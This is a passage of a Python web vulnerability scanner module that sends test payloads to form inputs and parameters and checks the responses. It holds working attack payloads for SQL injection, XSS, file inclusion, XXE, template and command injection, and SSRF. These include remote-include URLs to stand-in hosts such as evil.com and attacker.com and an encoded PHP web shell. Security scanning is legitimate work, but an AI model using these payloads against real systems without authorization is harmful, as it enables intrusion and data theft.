"""
Vulnerability Scanner Module - Standard Scan Phase

Enhanced vulnerability scanner with advanced detection capabilities for complex
SQL injection, XSS, file inclusion, command injection, and other web vulnerabilities.
"""

import asyncio
import time
import re
import json
import base64
import urllib.parse
from typing import Any, Dict, List, Set, Optional, Tuple
from urllib.parse import urljoin, urlparse, parse_qs, quote, unquote

# Third-party imports
import aiohttp
from bs4 import BeautifulSoup
from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn, TimeElapsedColumn

# Import local modules
try:
    from core.logger import get_logger
    from core.exceptions import YunseeScanException
    from utils.http_client import HTTPClient
    from utils.url_parser import URLParser
    from .input_detector import InputDetector
    from .crawler import WebCrawler
except ImportError:
    # Fallback for direct execution
    import logging
    get_logger = lambda: logging.getLogger(__name__)


class VulnerabilityScanner:
    """
    Enhanced vulnerability scanner module for standard scan phase.

    Features:
    - Advanced SQL injection detection (Error-based, Boolean-based, Time-based, Union-based)
    - Complex XSS vulnerability detection (Reflected, Stored, DOM-based)
    - File inclusion vulnerability detection (LFI, RFI)
    - Command injection detection
    - XXE (XML External Entity) injection
    - SSRF (Server-Side Request Forgery)
    - Authentication bypass testing
    - Session management vulnerabilities
    - CSRF vulnerability detection
    - Input validation bypass
    """

    def __init__(self, config: Any, logger: Any, http_client: Any):
        self.config = config
        self.logger = logger
        self.http_client = http_client
        self.url_parser = URLParser()

        # Scanner configuration
        self.max_payloads_per_test = self.config.get("vuln_scanner.max_payloads", 10)
        self.test_timeout = self.config.get("vuln_scanner.timeout", 30)
        self.delay_between_tests = self.config.get("vuln_scanner.delay", 0.5)
        self.verify_vulnerabilities = self.config.get("vuln_scanner.verify", True)
        self.test_depth = self.config.get("vuln_scanner.depth", "standard")  # basic, standard, deep

        # Vulnerability tracking
        self.discovered_vulnerabilities: List[Dict[str, Any]] = []
        self.tested_inputs: List[Dict[str, Any]] = []
        self.false_positives: List[Dict[str, Any]] = []

        # Statistics
        self.stats = {
            "total_tests": 0,
            "vulnerabilities_found": 0,
            "inputs_tested": 0,
            "false_positives": 0,
            "test_errors": 0,
            "sql_injection": 0,
            "xss": 0,
            "file_inclusion": 0,
            "command_injection": 0,
            "xxe": 0,
            "ssti": 0,
            "rce": 0,
            "ssrf": 0,
            "auth_bypass": 0,
            "csrf": 0
        }

        # Load vulnerability payloads
        self._load_payloads()

    async def scan(self, target: str, input_results: Optional[Dict[str, Any]] = None,
                   crawler_results: Optional[Dict[str, Any]] = None,
                   show_progress: bool = True) -> Dict[str, Any]:
        """
        Perform comprehensive vulnerability scanning.

        Args:
            target: Target URL to scan
            input_results: Optional input detection results
            crawler_results: Optional crawler results
            show_progress: Whether to show progress bar

        Returns:
            Dictionary containing vulnerability scan results
        """
        start_time = time.time()

        try:
            self.logger.info(f"Starting enhanced vulnerability scanning for {target}")

            # Initialize state
            self._reset_state()

            # Get input points to test
            if input_results and input_results.get("status") == "completed":
                self.logger.info("Using provided input detection results")
                inputs = input_results.get("results", {}).get("inputs", [])
                forms = input_results.get("results", {}).get("forms", [])
                parameters = input_results.get("results", {}).get("parameters", [])
                ajax_endpoints = input_results.get("results", {}).get("ajax_endpoints", [])
            else:
                # Run input detection
                self.logger.info("Running input detection for vulnerability scanning")
                input_detector = InputDetector(self.config, self.logger, self.http_client)
                input_results = await input_detector.scan(target, crawler_results, show_progress)

                if input_results.get("status") != "completed":
                    raise YunseeScanException("Input detection failed")

                inputs = input_results.get("results", {}).get("inputs", [])
                forms = input_results.get("results", {}).get("forms", [])
                parameters = input_results.get("results", {}).get("parameters", [])
                ajax_endpoints = input_results.get("results", {}).get("ajax_endpoints", [])

            # Filter testable inputs
            testable_inputs = [inp for inp in inputs if inp.get("testable", False)]
            testable_params = [param for param in parameters if param.get("testable", False)]

            total_tests = len(testable_inputs) + len(testable_params) + len(ajax_endpoints)

            if total_tests == 0:
                self.logger.warning("No testable input points found")
                return self._generate_results(target, time.time() - start_time)

            self.logger.info(f"Testing {total_tests} input points for vulnerabilities")

            # Test different vulnerability types with enhanced detection
            await self._test_sql_injection(testable_inputs + testable_params, show_progress)
            await self._test_xss_vulnerabilities(testable_inputs + testable_params, show_progress)
            await self._test_enhanced_file_inclusion(testable_inputs + testable_params, show_progress)
            await self._test_enhanced_command_injection(testable_inputs + testable_params, show_progress)
            await self._test_enhanced_xxe_injection(testable_inputs, show_progress)
            await self._test_ssti_vulnerabilities(testable_inputs + testable_params, show_progress)
            await self._test_enhanced_rce_vulnerabilities(testable_inputs + testable_params, show_progress)
            await self._test_ssrf_vulnerabilities(testable_inputs + testable_params, show_progress)
            await self._test_authentication_bypass(forms, show_progress)
            await self._test_csrf_vulnerabilities(forms, show_progress)

            # Test AJAX endpoints
            if ajax_endpoints:
                await self._test_ajax_endpoints(ajax_endpoints, show_progress)

            # Verify discovered vulnerabilities
            if self.verify_vulnerabilities and self.discovered_vulnerabilities:
                await self._verify_vulnerabilities(show_progress)

            duration = time.time() - start_time

            # Generate comprehensive results
            results = self._generate_results(target, duration)

            self.logger.info(f"Vulnerability scanning completed in {duration:.2f}s")
            self.logger.info(f"Found {len(self.discovered_vulnerabilities)} vulnerabilities")

            return results

        except Exception as e:
            self.logger.error(f"Vulnerability scanning failed: {e}")
            return {
                "target": target,
                "scan_duration": time.time() - start_time,
                "status": "failed",
                "error": str(e),
                "results": {}
            }

    def _reset_state(self):
        """Reset scanner state for new scan."""
        self.discovered_vulnerabilities.clear()
        self.tested_inputs.clear()
        self.false_positives.clear()

        # Reset statistics
        for key in self.stats:
            self.stats[key] = 0

    def _load_payloads(self):
        """Load vulnerability testing payloads."""
        # SQL Injection payloads - Enhanced for better detection
        self.sql_payloads = {
            "error_based": [
                "' OR '1'='1",
                "' OR 1=1--",
                "' OR 1=1#",
                "' OR 1=1/*",
                "') OR ('1'='1",
                "') OR (1=1)--",
                "' UNION SELECT NULL--",
                "' UNION SELECT 1,2,3--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
                "' AND (SELECT SUBSTRING(@@version,1,1))='5'--",
                # Additional error-based payloads for better detection
                "'",
                "''",
                "'\"",
                "' OR '1'='1' --",
                "' OR '1'='1' #",
                "' OR '1'='1'/*",
                "1' OR '1'='1",
                "1' OR '1'='1' --",
                "1' OR '1'='1' #",
                "admin'--",
                "admin'#",
                "admin'/*",
                "' OR 1=1 LIMIT 1--",
                "' OR 1=1 LIMIT 1#",
                "' UNION ALL SELECT NULL--",
                "' UNION ALL SELECT 1,2,3--"
            ],
            "boolean_based": [
                "' AND 1=1--",
                "' AND 1=2--",
                "' AND 'a'='a",
                "' AND 'a'='b",
                "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables)>999999--",
                # Additional boolean-based payloads
                "1' AND '1'='1",
                "1' AND '1'='2",
                "' AND 1=1 AND 'a'='a",
                "' AND 1=2 AND 'a'='a",
                "' AND (1=1)--",
                "' AND (1=2)--",
                "' AND 'admin'='admin",
                "' AND 'admin'='user",
                "1 AND 1=1",
                "1 AND 1=2",
                "' OR 'x'='x",
                "' OR 'x'='y"
            ],
            "time_based": [
                "'; WAITFOR DELAY '00:00:05'--",
                "' OR SLEEP(5)--",
                "' OR pg_sleep(5)--",
                "'; SELECT SLEEP(5)--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database() AND SLEEP(5))--",
                # Additional time-based payloads
                "' AND SLEEP(5)--",
                "' AND (SELECT SLEEP(5))--",
                "1' AND SLEEP(5)--",
                "1' AND (SELECT SLEEP(5))--",
                "'; WAITFOR DELAY '0:0:5'--",
                "' OR (SELECT SLEEP(5))--",
                "' UNION SELECT SLEEP(5)--"
            ],
            "union_based": [
                "' UNION SELECT NULL,NULL,NULL--",
                "' UNION SELECT 1,2,3--",
                "' UNION SELECT user(),database(),version()--",
                "' UNION SELECT table_name,column_name,NULL FROM information_schema.columns--",
                "' UNION SELECT schema_name,NULL,NULL FROM information_schema.schemata--",
                # Additional union-based payloads
                "' UNION SELECT NULL--",
                "' UNION SELECT 1--",
                "' UNION SELECT 1,2--",
                "' UNION SELECT 1,2,3,4--",
                "' UNION SELECT 1,2,3,4,5--",
                "' UNION ALL SELECT NULL,NULL,NULL--",
                "' UNION ALL SELECT 1,2,3--",
                "' UNION SELECT @@version,NULL,NULL--",
                "' UNION SELECT user(),NULL,NULL--",
                "' UNION SELECT database(),NULL,NULL--",
                "' ORDER BY 1--",
                "' ORDER BY 2--",
                "' ORDER BY 3--",
                "' ORDER BY 100--"
            ]
        }

        # XSS payloads - Enhanced for better detection
        self.xss_payloads = {
            "basic": [
                "<script>alert('XSS')</script>",
                "<img src=x onerror=alert('XSS')>",
                "<svg onload=alert('XSS')>",
                "javascript:alert('XSS')",
                "<iframe src=javascript:alert('XSS')></iframe>",
                # Additional basic payloads
                "<script>alert(1)</script>",
                "<script>alert(document.domain)</script>",
                "<script>alert(document.cookie)</script>",
                "<img src=x onerror=alert(1)>",
                "<svg onload=alert(1)>",
                "<body onload=alert(1)>",
                "<input onfocus=alert(1) autofocus>",
                "<select onfocus=alert(1) autofocus>",
                "<textarea onfocus=alert(1) autofocus>",
                "<keygen onfocus=alert(1) autofocus>",
                "<video><source onerror=alert(1)>"
            ],
            "encoded": [
                "%3Cscript%3Ealert('XSS')%3C/script%3E",
                "&lt;script&gt;alert('XSS')&lt;/script&gt;",
                "&#60;script&#62;alert('XSS')&#60;/script&#62;",
                "\\u003cscript\\u003ealert('XSS')\\u003c/script\\u003e",
                # Additional encoded payloads
                "%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E",
                "&lt;img src=x onerror=alert(1)&gt;",
                "&#60;img src=x onerror=alert(1)&#62;",
                "%3Csvg%20onload%3Dalert(1)%3E",
                "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;",
                "\\x3Cscript\\x3Ealert(1)\\x3C/script\\x3E"
            ],
            "filter_bypass": [
                "<ScRiPt>alert('XSS')</ScRiPt>",
                "<script>alert(String.fromCharCode(88,83,83))</script>",
                "<img src=\"x\" onerror=\"alert('XSS')\">",
                "<svg><script>alert('XSS')</script></svg>",
                "<details open ontoggle=alert('XSS')>",
                "<marquee onstart=alert('XSS')>XSS</marquee>",
                # Additional filter bypass payloads
                "<script>alert`1`</script>",
                "<script>alert(1)</script>",
                "<script>eval('alert(1)')</script>",
                "<script>Function('alert(1)')()</script>",
                "<img src=x onerror=alert`1`>",
                "<svg onload=alert`1`>",
                "<iframe srcdoc='<script>alert(1)</script>'>",
                "<object data='javascript:alert(1)'>",
                "<embed src='javascript:alert(1)'>",
                "<form><button formaction='javascript:alert(1)'>XSS</button></form>",
                "<math><mi//xlink:href=\"data:x,<script>alert(1)</script>\">",
                "<table background=\"javascript:alert(1)\">",
                "<a href=\"javascript:alert(1)\">XSS</a>",
                "<img src=\"javascript:alert(1)\">",
                "<img dynsrc=\"javascript:alert(1)\">",
                "<img lowsrc=\"javascript:alert(1)\">"
            ],
            "dom_based": [
                "#<script>alert('XSS')</script>",
                "javascript:alert('XSS')",
                "data:text/html,<script>alert('XSS')</script>",
                "<img src=x onerror=eval(atob('YWxlcnQoJ1hTUycpOw=='))>",
                # Additional DOM-based payloads
                "javascript:alert(1)",
                "javascript:alert(document.domain)",
                "javascript:alert(document.cookie)",
                "data:text/html,<script>alert(1)</script>",
                "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
                "#<img src=x onerror=alert(1)>",
                "#<svg onload=alert(1)>"
            ]
        }

        # File inclusion payloads
        self.file_inclusion_payloads = {
            "lfi_linux": [
                "../../../etc/passwd",
                "../../../../etc/passwd",
                "../../../../../etc/passwd",
                "../../../../../../etc/passwd",
                "/etc/passwd",
                "....//....//....//etc/passwd",
                "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                "..%252f..%252f..%252fetc%252fpasswd"
            ],
            "lfi_windows": [
                "../../../windows/system32/drivers/etc/hosts",
                "../../../../windows/system32/drivers/etc/hosts",
                "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
                "C:\\windows\\system32\\drivers\\etc\\hosts",
                "%2e%2e%5c%2e%2e%5c%2e%2e%5cwindows%5csystem32%5cdrivers%5cetc%5chosts"
            ],
            "rfi": [
                "http://evil.com/shell.txt",
                "https://evil.com/shell.txt",
                "ftp://evil.com/shell.txt",
                "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+"
            ]
        }

        # Command injection payloads
        self.command_injection_payloads = {
            "unix": [
                "; id",
                "| id",
                "&& id",
                "|| id",
                "; cat /etc/passwd",
                "| cat /etc/passwd",
                "; ls -la",
                "| ls -la",
                "`id`",
                "$(id)",
                "${IFS}id",
                ";sleep 5",
                "|sleep 5"
            ],
            "windows": [
                "& dir",
                "| dir",
                "&& dir",
                "|| dir",
                "; dir",
                "& type C:\\windows\\system32\\drivers\\etc\\hosts",
                "| type C:\\windows\\system32\\drivers\\etc\\hosts",
                "& ping -n 5 127.0.0.1",
                "| ping -n 5 127.0.0.1"
            ]
        }

        # Enhanced XXE payloads with better detection
        self.xxe_payloads = {
            "file_read_linux": [
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hosts">]><foo>&xxe;</foo>',
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///proc/version">]><foo>&xxe;</foo>',
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/issue">]><foo>&xxe;</foo>'
            ],
            "file_read_windows": [
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/system32/drivers/etc/hosts">]><foo>&xxe;</foo>',
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>',
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/boot.ini">]><foo>&xxe;</foo>'
            ],
            "ssrf_detection": [
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>',
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://metadata.google.internal/computeMetadata/v1/">]><foo>&xxe;</foo>',
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:80/">]><foo>&xxe;</foo>'
            ],
            "parameter_entity": [
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]><foo></foo>',
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/xxe.dtd">%xxe;]><foo></foo>'
            ],
            "php_wrappers": [
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">]><foo>&xxe;</foo>',
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>',
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "data://text/plain;base64,cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaA==">]><foo>&xxe;</foo>'
            ]
        }

        # SSTI (Server-Side Template Injection) payloads
        self.ssti_payloads = {
            "jinja2": [
                "{{7*7}}", "{{7*'7'}}", "{{config}}", "{{config.items()}}",
                "{{request}}", "{{request.environ}}", "{{request.environ['PATH']}}",
                "{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}",
                "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
                "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}"
            ],
            "twig": [
                "{{7*7}}", "{{7*'7'}}", "{{_self}}", "{{_self.env}}",
                "{{_self.env.getExtension('Twig_Extension_Core').getTokenParsers()}}",
                "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}",
                "{{_self.env.enableDebug()}}{{_self.env.enableAutoReload()}}"
            ],
            "smarty": [
                "{7*7}", "{$smarty.version}", "{php}echo `id`;{/php}",
                "{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,'<?php passthru($_GET[cmd]); ?>',true)}",
                "{system('id')}", "{exec('id')}"
            ],
            "freemarker": [
                "${7*7}", "${'7'*7}", "${product.getClass()}",
                "${product.getClass().getProtectionDomain()}",
                "${product.getClass().getProtectionDomain().getCodeSource()}",
                "<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}"
            ],
            "velocity": [
                "#set($ex=$rt.getRuntime().exec('id'))$ex.waitFor()#set($out=$ex.getInputStream())#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end",
                "#set($rt = $ex.getClass().forName('java.lang.Runtime'))#set($chr = $ex.getClass().forName('java.lang.Character'))#set($str = $ex.getClass().forName('java.lang.String'))",
                "$ex.getClass().forName('java.lang.Runtime').getRuntime().exec('id')"
            ]
        }

        # Enhanced file inclusion payloads
        self.file_inclusion_payloads = {
            "lfi_linux": [
                "../../../etc/passwd", "../../../../etc/passwd", "../../../../../etc/passwd",
                "../../../../../../etc/passwd", "/etc/passwd", "....//....//....//etc/passwd",
                "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "..%252f..%252f..%252fetc%252fpasswd",
                "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd", "..%c1%9c..%c1%9c..%c1%9cetc%c1%9cpasswd",
                "/etc/passwd%00", "../../../etc/passwd%00.jpg", "....//....//....//etc//passwd",
                "/var/log/apache2/access.log", "/var/log/apache2/error.log", "/proc/self/environ",
                "/proc/version", "/proc/cmdline", "/etc/issue", "/etc/hostname"
            ],
            "lfi_windows": [
                "../../../windows/system32/drivers/etc/hosts", "../../../../windows/system32/drivers/etc/hosts",
                "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts", "C:\\windows\\system32\\drivers\\etc\\hosts",
                "%2e%2e%5c%2e%2e%5c%2e%2e%5cwindows%5csystem32%5cdrivers%5cetc%5chosts",
                "C:\\windows\\win.ini", "C:\\boot.ini", "C:\\windows\\system.ini",
                "C:\\windows\\system32\\config\\sam", "C:\\windows\\repair\\sam"
            ],
            "rfi": [
                "http://attacker.com/shell.txt", "https://attacker.com/shell.txt",
                "ftp://attacker.com/shell.txt", "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+",
                "php://input", "php://filter/read=convert.base64-encode/resource=index.php",
                "expect://id", "zip://shell.jpg%23shell.php"
            ],
            "log_poisoning": [
                "/var/log/apache2/access.log", "/var/log/apache2/error.log",
                "/var/log/nginx/access.log", "/var/log/nginx/error.log",
                "/var/log/httpd/access_log", "/var/log/httpd/error_log",
                "/proc/self/environ", "/proc/self/fd/0", "/proc/self/fd/1", "/proc/self/fd/2"
            ]
        }

        # Enhanced RCE payloads
        self.rce_payloads = {
            "command_injection_unix": [
                "; id", "| id", "&& id", "|| id", "; cat /etc/passwd", "| cat /etc/passwd",
                "; ls -la", "| ls -la", "`id`", "$(id)", "${IFS}id", ";sleep 5", "|sleep 5",
                "; whoami", "| whoami", "; uname -a", "| uname -a", "; ps aux", "| ps aux",
                "$((7*7))", "${7*7}", "$(echo 'id')", "`echo 'id'`", ";echo 'vulnerable'",
                "|echo 'vulnerable'", "&&echo 'vulnerable'", "||echo 'vulnerable'"
            ],
            "command_injection_windows": [
                "& dir", "| dir", "&& dir", "|| dir", "; dir", "& type C:\\windows\\system32\\drivers\\etc\\hosts",
                "| type C:\\windows\\system32\\drivers\\etc\\hosts", "& ping -n 5 127.0.0.1",
                "| ping -n 5 127.0.0.1", "& whoami", "| whoami", "& systeminfo", "| systeminfo",
                "&echo 'vulnerable'", "|echo 'vulnerable'", "&&echo 'vulnerable'", "||echo 'vulnerable'"
            ],
            "code_injection_php": [
                "<?php system('id'); ?>", "<?php echo shell_exec('id'); ?>", "<?php passthru('id'); ?>",
                "<?php exec('id'); ?>", "<?=`id`?>", "<?=system('id')?>", "<?=shell_exec('id')?>",
                "${@system('id')}", "${@shell_exec('id')}", "${@passthru('id')}", "${@exec('id')}"
            ],
            "deserialization": [
                'O:8:"stdClass":1:{s:4:"test";s:2:"id";}',
                'a:1:{i:0;O:8:"stdClass":1:{s:4:"test";s:2:"id";}}',
                'O:4:"Test":1:{s:4:"cmd";s:2:"id";}',
                'rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEZXhpdHQABGNhbGN4'
            ]
        }

        # SSRF payloads
        self.ssrf_payloads = [
            "http://127.0.0.1:80",
            "http://localhost:80",
            "http://169.254.169.254/latest/meta-data/",
            "http://metadata.google.internal/computeMetadata/v1/",
            "file:///etc/passwd",
            "file:///c:/windows/system32/drivers/etc/hosts",
            "gopher://127.0.0.1:80/",
            "dict://127.0.0.1:80/"
        ]

    async def _test_sql_injection(self, inputs: List[Dict[str, Any]], show_progress: bool):
        """
        Test for SQL injection vulnerabilities.

        Args:
            inputs: List of input points to test
            show_progress: Whether to show progress
        """
        if not inputs:
            return

        self.logger.info(f"Testing {len(inputs)} inputs for SQL injection")

        if show_progress:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                TimeElapsedColumn(),
                refresh_per_second=4,
                transient=True
            ) as progress:
                task = progress.add_task("Testing SQL injection...", total=len(inputs))

                for input_data in inputs:
                    await self._test_input_sql_injection(input_data)
                    progress.update(task, advance=1)

                    # Add delay between tests
                    if self.delay_between_tests > 0:
                        await asyncio.sleep(self.delay_between_tests)
        else:
            for input_data in inputs:
                await self._test_input_sql_injection(input_data)
                if self.delay_between_tests > 0:
                    await asyncio.sleep(self.delay_between_tests)

    async def _test_input_sql_injection(self, input_data: Dict[str, Any]):
        """
        Test a single input for SQL injection.

        Args:
            input_data: Input data dictionary
        """
        input_name = input_data.get("name", "")
        if not input_name:
            return

        # Test different SQL injection types
        for injection_type, payloads in self.sql_payloads.items():
            for payload in payloads[:self.max_payloads_per_test]:
                try:
                    vulnerability = await self._test_sql_payload(input_data, payload, injection_type)
                    if vulnerability:
                        self.discovered_vulnerabilities.append(vulnerability)
                        self.stats["sql_injection"] += 1
                        self.stats["vulnerabilities_found"] += 1

                        # Log the discovery (debug level to reduce noise)
                        self.logger.debug(f"SQL injection found: {vulnerability['type']} in {input_name}")

                        # Skip remaining payloads for this type if vulnerability found
                        break

                except Exception as e:
                    self.logger.debug(f"Error testing SQL payload on {input_name}: {e}")
                    self.stats["test_errors"] += 1

                self.stats["total_tests"] += 1

    async def _test_sql_payload(self, input_data: Dict[str, Any], payload: str,
                               injection_type: str) -> Optional[Dict[str, Any]]:
        """
        Test a specific SQL injection payload.

        Args:
            input_data: Input data dictionary
            payload: SQL injection payload
            injection_type: Type of injection (error_based, boolean_based, etc.)

        Returns:
            Vulnerability data if found, None otherwise
        """
        try:
            # Prepare the test request
            test_data = await self._prepare_test_request(input_data, payload)
            if not test_data:
                return None

            # Send the test request
            start_time = time.time()
            response = await self.http_client.request(
                method=test_data["method"],
                url=test_data["url"],
                data=test_data.get("data"),
                params=test_data.get("params"),
                timeout=self.test_timeout
            )
            response_time = time.time() - start_time

            # Analyze response for SQL injection indicators
            if self._analyze_sql_response(response, payload, injection_type, response_time):
                return {
                    "type": f"SQL Injection ({injection_type})",
                    "severity": "High",
                    "input_name": input_data.get("name"),
                    "input_type": input_data.get("type"),
                    "payload": payload,
                    "url": test_data["url"],
                    "method": test_data["method"],
                    "parameter": input_data.get("name"),
                    "evidence": self._extract_sql_evidence(response, injection_type),
                    "response_time": response_time,
                    "status_code": response.get("status_code"),
                    "confidence": self._calculate_sql_confidence(response, injection_type, response_time),
                    "impact": "Database access, data extraction, potential system compromise",
                    "recommendation": "Use parameterized queries and input validation"
                }

        except asyncio.TimeoutError:
            # Timeout might indicate time-based SQL injection
            if injection_type == "time_based" and "SLEEP" in payload.upper():
                return {
                    "type": "SQL Injection (time_based)",
                    "severity": "High",
                    "input_name": input_data.get("name"),
                    "payload": payload,
                    "url": test_data["url"],
                    "evidence": "Request timeout indicates time-based SQL injection",
                    "confidence": "Medium",
                    "impact": "Database access through time-based blind injection",
                    "recommendation": "Use parameterized queries and input validation"
                }
        except Exception as e:
            self.logger.debug(f"Error in SQL payload test: {e}")

        return None

    def _analyze_sql_response(self, response: Dict[str, Any], payload: str,
                             injection_type: str, response_time: float) -> bool:
        """
        Analyze response for SQL injection indicators with enhanced accuracy.

        Args:
            response: HTTP response data
            payload: SQL injection payload used
            injection_type: Type of injection tested
            response_time: Response time in seconds

        Returns:
            True if SQL injection detected
        """
        content = response.get("content", "").lower()
        status_code = response.get("status_code", 0)

        # Error-based detection - More precise error patterns
        if injection_type == "error_based":
            # High confidence SQL error patterns
            high_confidence_errors = [
                "you have an error in your sql syntax",
                "check the manual that corresponds to your mysql server version",
                "quoted string not properly terminated",
                "unclosed quotation mark after the character string",
                "ora-00933: sql command not properly ended",
                "ora-00942: table or view does not exist",
                "postgresql: error:",
                "sqlite_query(): no such table",
                "microsoft ole db provider for odbc drivers",
                "mysql_fetch_array(): supplied argument is not a valid mysql result",
                "mysql_num_rows(): supplied argument is not a valid mysql result",
                "pg_query(): query failed:",
                "warning: mysql_"
            ]

            # Medium confidence patterns (require additional context)
            medium_confidence_errors = [
                "sql syntax", "mysql_fetch", "ora-", "postgresql", "sqlite",
                "database error", "invalid query", "syntax error"
            ]

            # Check for high confidence errors first
            for error in high_confidence_errors:
                if error in content:
                    return True

            # For medium confidence errors, require additional SQL context
            medium_error_found = any(error in content for error in medium_confidence_errors)
            if medium_error_found:
                # Require additional SQL-related context
                sql_context_indicators = [
                    "select", "from", "where", "insert", "update", "delete",
                    "table", "column", "database", "mysql", "postgresql"
                ]
                if any(indicator in content for indicator in sql_context_indicators):
                    return True

        # Boolean-based detection - Much more restrictive
        elif injection_type == "boolean_based":
            if status_code == 200:
                # Require very specific indicators of successful boolean injection
                # Check if the payload is actually reflected in a SQL context
                payload_lower = payload.lower()

                # Look for actual SQL boolean logic execution indicators
                boolean_execution_patterns = [
                    "where 1=1", "where 1=0", "and 1=1", "and 1=0",
                    "or 1=1", "or 1=0", "where true", "where false"
                ]

                # Check for database-specific boolean responses
                db_boolean_indicators = [
                    "mysql", "postgresql", "oracle", "sqlite", "mssql"
                ]

                # Only flag if we see actual boolean SQL execution patterns
                has_boolean_execution = any(pattern in content for pattern in boolean_execution_patterns)
                has_db_context = any(indicator in content for indicator in db_boolean_indicators)

                # Additional check: look for payload reflection in dangerous context
                dangerous_reflection = False
                if payload_lower in content:
                    # Check if payload appears in SQL-like context
                    payload_index = content.find(payload_lower)
                    context = content[max(0, payload_index-50):payload_index+len(payload_lower)+50]
                    if any(sql_word in context for sql_word in ["select", "where", "from", "and", "or"]):
                        dangerous_reflection = True

                return has_boolean_execution and (has_db_context or dangerous_reflection)

        # Time-based detection - More robust timing analysis
        elif injection_type == "time_based":
            # Increase threshold to reduce false positives from network delays
            if response_time > 4.5:  # Increased threshold
                return True
            # For SLEEP payloads, be more lenient but still careful
            elif "sleep" in payload.lower() and response_time > 3.5:
                return True

        # Union-based detection - More precise patterns
        elif injection_type == "union_based":
            if status_code == 200:
                # High confidence union injection indicators
                high_confidence_union = [
                    "user()", "database()", "version()", "@@version",
                    "current_user", "system_user", "session_user",
                    "information_schema.tables", "information_schema.columns",
                    "table_schema", "table_name", "column_name"
                ]

                # Medium confidence indicators (need additional context)
                medium_confidence_union = [
                    "mysql", "root@", "localhost", "concat(", "group_concat(",
                    "union select", "null,null", "0x"
                ]

                # Check for high confidence indicators
                for indicator in high_confidence_union:
                    if indicator in content:
                        return True

                # For medium confidence, require multiple indicators
                medium_matches = sum(1 for indicator in medium_confidence_union if indicator in content)
                if medium_matches >= 2:
                    return True

        return False

    def _extract_sql_evidence(self, response: Dict[str, Any], injection_type: str) -> str:
        """Extract evidence of SQL injection from response."""
        content = response.get("content", "")

        if injection_type == "error_based":
            # Extract SQL error messages
            error_patterns = [
                r"(sql syntax.*?error.*?line \d+)",
                r"(mysql_fetch.*?error)",
                r"(ora-\d+.*?error)",
                r"(postgresql.*?error)",
                r"(sqlite.*?error)"
            ]

            for pattern in error_patterns:
                match = re.search(pattern, content, re.IGNORECASE)
                if match:
                    return match.group(1)[:200]  # Limit length

        return f"Response indicates {injection_type} SQL injection"

    def _calculate_sql_confidence(self, response: Dict[str, Any], injection_type: str,
                                 response_time: float) -> str:
        """Calculate confidence level for SQL injection detection with enhanced accuracy."""
        content = response.get("content", "").lower()
        status_code = response.get("status_code", 0)
        content_length = len(content)

        confidence_score = 0

        if injection_type == "error_based":
            # High confidence SQL error patterns
            high_confidence_errors = [
                "sql syntax", "mysql_fetch_array", "mysql_fetch_assoc", "mysql_num_rows",
                "ora-00", "ora-01", "postgresql error", "sqlite_query", "sqlite_exec",
                "you have an error in your sql", "check the manual that corresponds",
